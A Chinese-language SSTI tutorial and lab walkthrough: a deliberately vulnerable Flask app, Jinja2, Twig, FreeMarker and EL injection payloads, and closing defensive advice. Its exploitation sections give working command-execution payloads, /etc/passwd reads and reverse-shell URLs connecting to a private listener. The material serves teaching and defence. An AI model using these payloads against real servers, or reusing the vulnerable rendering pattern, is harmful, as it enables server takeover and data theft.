# **服务端模板注入(SSTI)** 

`Server-Side Template Injection`

## **· 什么是模板引擎**

> **模板引擎** 是一种将静态模板内容与动态数据结合，以生成最终 HTML（或其他格式）页面的技术。它的目的是将业务逻辑（后端代码）与页面表现（前端视图）分离，让开发更清晰。

> 假设你有一个用户主页，需要显示用户名。

- **静态模板文件** (`template.html`)：

  ```html
  <h1>Welcome, {{ user.name }}!</h1>
  <p>Your email is: {{ user.email }}</p>
  ```

- **后端代码**：

  ```python
  user = {
      'name': 'Alice',
      'email': 'alice@example.com'
  }
  return render_template('template.html', user=user)
  ```

- **最终生成的 HTML**：

  ```html
  <h1>Welcome, Alice!</h1>
  <p>Your email is: alice@example.com</p>
  ```

这里的 `{{ ... }}` 就是模板引擎的语法，它告诉引擎：“这里的内容是动态的，需要用后端传过来的数据替换。”

> 常见的模板引擎有：
>
> - `Java`: Thymeleaf, FreeMarker, Velocity
> - `Python`: Jinja2, Mako, Tornado.template
> - `JavaScript`: Pug (formerly Jade), Handlebars, EJS
> - `PHP`: Smarty, Twig
> - `.NET`: Razor

---

## **· 什么是服务端模板注入**

> **服务端模板注入**发生在攻击者能够将恶意模板语法插入到用户输入中，并且该输入被后端模板引擎**直接执行**，而非仅仅作为数据显示。

### 1. 漏洞产生的原因

> 当开发者不小心（或为了方便）将用户输入直接**拼接**到模板字符串中，而不是通过标准的“数据传递”方式时，漏洞就产生了。

**安全的方式（数据绑定）：**

```python
# 用户输入被当作一个值传递给模板
user_input = request.args.get('name')
return render_template('safe.html', username=user_input)
```

在模板 `safe.html` 中：`<p>Hello, {{ username }}</p>`。即使用户输入包含 `{{ 7*7 }}`，它也只会被显示为文本 `{{ 7*7 }}`，而不会被计算为 `49`。

**危险的方式（模板拼接）：**

```python
# 用户输入被直接拼接到模板字符串里
user_input = request.args.get('name')
template_string = f"<p>Hello, {user_input}</p>" # 危险的字符串格式化
return render_template_string(template_string) # 直接渲染字符串
```

如果用户输入是 `{{ 7*7 }}`，模板引擎会看到：`<p>Hello, {{ 7*7 }}</p>`，并将其渲染为 `<p>Hello, 49</p>`。这就完成了一次`SSTI`攻击。

### 2. SSTI的危害

**远程代码执行**：在服务器上执行任意命令，完全控制服务器。

**读取敏感文件**：读取服务器上的 `/etc/passwd`、配置文件、源代码等。

**篡改网站内容**：修改网页，植入恶意链接或钓鱼内容。

**内网探测**：以服务器为跳板，攻击内网其他系统。

**作为持久化后门**：在服务器上写入`Webshell`，维持长期访问。

### 3. 利用漏洞

> 一旦确认了引擎类型，攻击者就会寻找该引擎中能执行系统命令或访问敏感对象的方法。

`以Python Jinja2为例：`

#### 探索环境

```python
# 查看所有内建方法和类
{{ ''.__class__ }}

# 查看对象的继承链（MRO）
{{ ''.__class__.__mro__ }}

# 获取基类 object
{{ ''.__class__.__mro__[1] }}


# 获取 object 的所有子类
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

#### 寻找危险的类

在 `__subclasses__()` 返回的列表中，寻找如 `os._wrap_close`、`subprocess.Popen` 等可以执行命令的类。假设 `Popen` 在索引 400 的位置。

#### 执行系统命令

```python
# 通过索引获取 Popen 类
{{ ''.__class__.__mro__[1].__subclasses__()[400]('whoami', shell=True, stdout=-1).communicate() }}

# 另一种方式：通过配置导入 os 模块
{{ config.__class__.__init__.__globals__['os'].popen('whoami').read() }}
```

`其他引擎示例`

**Twig (PHP)**:

```php
{{ _self.env.registerUndefinedFilterCallback("exec") }}
{{ _self.env.getFilter("cat /etc/passwd") }}
```

**FreeMarker (Java)**:

```java
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("whoami") }
```

---

## **· 漏洞复现**

> 简单搭建了一个Python环境

```python
from flask import Flask, request, render_template_string, render_template
app = Flask(__name__)
# 模拟一些数据
class User:
    def __init__(self, name, is_admin=False):
        self.name = name
        self.is_admin = is_admin
# 存在SSTI漏洞的路由 - 错误地使用render_template_string
@app.route('/vulnerable')
def vulnerable():
    # 获取用户输入（比如从URL参数）
    username = request.args.get('name', 'Guest')
    # 危险操作：直接将用户输入拼接到模板中
    template = f"""
    <html>
    <head><title>User Profile</title></head>
    <body>
        <h1>Welcome, {username}!</h1>
        <p>This is your profile page.</p>
    </body>
    </html>
    """
    return render_template_string(template)
# 另一个漏洞示例 - 使用不同的模板语法
@app.route('/search')
def search():
    query = request.args.get('q', '')
    # 危险的字符串格式化
    template = """
    <html>
    <body>
        <h2>Search Results for: %s</h2>
        <p>No results found.</p>
    </body>
    </html>
    """ % query
    return render_template_string(template)
# 安全的路由 - 作为对比
@app.route('/safe')
def safe():
    username = request.args.get('name', 'Guest')
    # 安全的方式：通过参数传递数据
    return render_template('safe_template.html', username=username)
# 更隐蔽的漏洞 - 在注释或隐藏字段中
@app.route('/contact')
def contact():
    user_data = request.args.get('data', '')
    template = f"""
    <html>
    <body>
        <form action="/submit" method="post">
            <input type="text" name="name" placeholder="Your Name">
            <!-- User data: {user_data} -->
            <input type="submit" value="Submit">
        </form>
    </body>
    </html>
    """
    return render_template_string(template)
if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)
```

![1763383478725](images/1763383478725.png)

### 1. 基本探测

> 在浏览器中访问：

```bash
http://localhost:5000/vulnerable?name={{7*7}}
```

![1763383547704](images/1763383547704.png)

> 页面显示 `Welcome, 49!` 而不是 `Welcome, {{7*7}}!`，说明存在`SSTI`漏洞。

### 2. 探索环境

```text
http://localhost:5000/vulnerable?name={{''.__class__}}
```

![1763383653639](images/1763383653639.png)

> 这会显示字符串类的信息。

### 3. 查看方法解析顺序(MRO)

```txt
http://localhost:5000/vulnerable?name={{''.__class__.__mro__}}
```

![1763383722358](images/1763383722358.png)

- `''`：一个空字符串对象
- `.__class__`：获取这个字符串对象的类 → `<class 'str'>`
- `.__mro__`：Method Resolution Order（方法解析顺序），返回类的继承链

### 4. 获取所有子类

```text
http://localhost:5000/vulnerable?name={{''.__class__.__mro__[1].__subclasses__()}}
```

![1763383792031](images/1763383792031.png)

- `''.__class__.__mro__`：得到 `(<class 'str'>, <class 'object'>)`
- `[1]`：取元组的第二个元素 → `<class 'object'>`
- `.__subclasses__()`：获取object类的所有直接子类

> 这会显示object的所有子类列表。

### 5. 寻找可利用的类

> 我们需要在子类列表中寻找可以执行命令的类，如 `os._wrap_close` 或 `subprocess.Popen`。
>
> 首先，找到 `Popen` 的位置：

```python
test_payload = "{{ ''.__class__.__mro__[1].__subclasses__() }}"
```

![1763383991733](images/1763383991733.png)

### 6. 执行系统命令(RCE)

> 类太多了不好找，使用BurpSuit测试器把该字段设置为攻击载荷暴力测试，看响应哪次执行命令就行了

![1763385095367](images/1763385095367.png)

`建议优先使用更简单的方法->全局配置调用OS模块`

```bash
http://10.0.0.222:5000/vulnerable?name={{config.__class__.__init__.__globals__['os'].popen('whoami').read()}}
```

![1763384487469](images/1763384487469.png)

> bash反弹测试

```bash
#===================== 使用Python反弹Shell(最好用) ====================
http://10.0.0.222:5000/vulnerable?name={{config.__class__.__init__.__globals__['os'].popen("python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"10.0.0.104\",1234));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])'").read()}}
#============================== 上述简化版 =====================
http://10.0.0.222:5000/vulnerable?name={{config.__class__.__init__.__globals__['__builtins__']['__import__']('os').popen('python3 -c \"import socket,subprocess,os;s=socket.socket();s.connect((\\\"10.0.0.104\\\",1234));[os.dup2(s.fileno(),f)for f in(0,1,2)];subprocess.call([\\\"/bin/bash\\\",\\\"-i\\\"])\"').read()}}
#============================ 后台执行 =================================
http://10.0.0.222:5000/vulnerable?name={{config.__class__.__init__.__globals__['os'].popen("nohup bash -c 'bash -i >& /dev/tcp/10.0.0.104/1234 0>&1' >/dev/null 2>&1 &").read()}}
#=============================== 基于Bash ======================
http://10.0.0.222:5000/vulnerable?name={{config.__class__.__init__.__globals__['os'].popen("bash -c 'bash -i >& /dev/tcp/10.0.0.104/1234 0>&1'").read()}}
```

> kali监听1234端口

```bash
┌──(root㉿jarway)-[~]
└─# nc -lvvp 1234
listening on [any] 1234 ...
```

![1763385383785](images/1763385383785.png)

> 发送Payload

![1763391055283](images/1763391055283.png)

> bash反弹成功

![1763391088245](images/1763391088245.png)

- `config`：Flask的配置对象，包含应用配置信息
- `.__class__`：获取config对象的类（类型）
- `.__init__`：获取类的初始化方法
- `.__globals__`：获取函数所在的全局命名空间（包含所有导入的模块）
- `['os']`：从全局命名空间中获取os模块
- `.popen()`：调用os模块的popen方法执行系统命令
- `.read()`：读取popen命令执行的输出

> 我发现bash反弹过程中，只有基于python的成功了；其余全部失败，我简单分析了一下原因 :
>
>  `执行环境差异(最可能有可能)`
>
> - Python反弹Shell：在当前进程环境中执行，继承了Web服务的环境变量、工作目录和权限
> - Bash反弹Shell：通常会启动新的Shell进程，可能会重置环境或受到限制
>
> `网络连接处理方式(有可能，其他漏洞的bash反弹全部成功)`
>
> - Python：直接使用socket库建立TCP连接，控制更精细
> - Bash：使用重定向(`>& /dev/tcp/`)，可能被限制或不可用
>
> `进程管理差异`
>
> - Python：在当前进程空间中执行，保持连接
> - Bash：可能因为信号处理、作业控制等问题被终止

### 7. 读取文件

```text
http://10.0.0.222:5000/vulnerable?name={{config.__class__.__init__.__globals__['__builtins__']['__import__']('os').popen('cat /etc/passwd').read()}}
```

- `config.__class__.__init__.__globals__`：获取全局命名空间
- `['__builtins__']`：访问Python内置函数和类
- `['open']`：获取内置的`open()`函数
- `('/etc/passwd').read()`：打开文件并读取内容

![1763391834626](images/1763391834626.png)

---

## **· 表达式语言注入(ELi)**

> `ELi是什么`：是SSTI的一个子集。它特指攻击者能够将恶意表达式注入到表达式语言的上下文中并执行。
>
> `目标`：表达式语言。EL通常被嵌入在模板内部，用于访问和操作后端数据模型，它本身通常不负责控制整个页面的流程和结构，而是负责计算单个表达式的结果。
>
> `范围`：一种特定类型的SSTI。

所有的EL注入都可以被归类为服务端模板注入，但并非所有的服务端模板注入都是EL注入。

- SSTI 是一个更大的概念，它的攻击面是整个模板。
- ELI 是SSTI概念下的一个具体技术实现，它的攻击面是模板中的表达式片段。

`注入格式（通常出现在JavaWeb应用-xxx.jsp页面）`

### 1. 基本EL表达式注入

> 在搜索框中输入：

```txt
${7*7}
${pageContext.request.contextPath}
${header['User-Agent']}
```

### 2. 信息泄露

```txt
${session}
${applicationScope}
${initParam}
```

### 3. 命令执行

#### 3.1 获取系统信息

```el
${systemProperties['os.name']}
${systemProperties['user.home']}
${systemProperties['java.version']}
```

#### 3.2通过EL调用Servlet执行命令

> 访问：

```text
http://localhost:8080/elivuln/exploit?cmd=whoami
http://localhost:8080/elivuln/exploit?cmd=ls -la
http://localhost:8080/elivuln/exploit?cmd=ifconfig
http://localhost:8080/elivuln/exploit?cmd=bash -i <& /dev/tcp/xxx.xxx.xxx.xxx/port 0<&1
```

---

## **· SSTI防御**

### 1. 输入验证与过滤

- **严格白名单**：只允许预定义的安全字符
- **黑名单过滤**：过滤 `{{ }}`、`{% %}`、`__class__`、`__globals__` 等危险关键词
- **内容安全策略**：限制用户输入的格式和内容类型

### 2. 安全的模板使用方式

```python
#危险：直接拼接
template = f"Hello, {user_input}"
return render_template_string(template)

#安全：通过参数传递
return render_template('template.html', username=user_input)
```

### 3. 上下文感知转义

- 根据输出位置自动转义（HTML、JS、CSS上下文）
- 使用模板引擎内置的自动转义功能
- 避免手动转义，防止遗漏

### 4. 沙箱环境

- 启用模板引擎的沙箱模式
- 限制可访问的函数和模块
- 禁用危险的操作和属性访问

### 5. 最小权限原则

- Web应用以低权限用户运行
- 限制文件系统访问权限
- 禁用不必要的系统命令

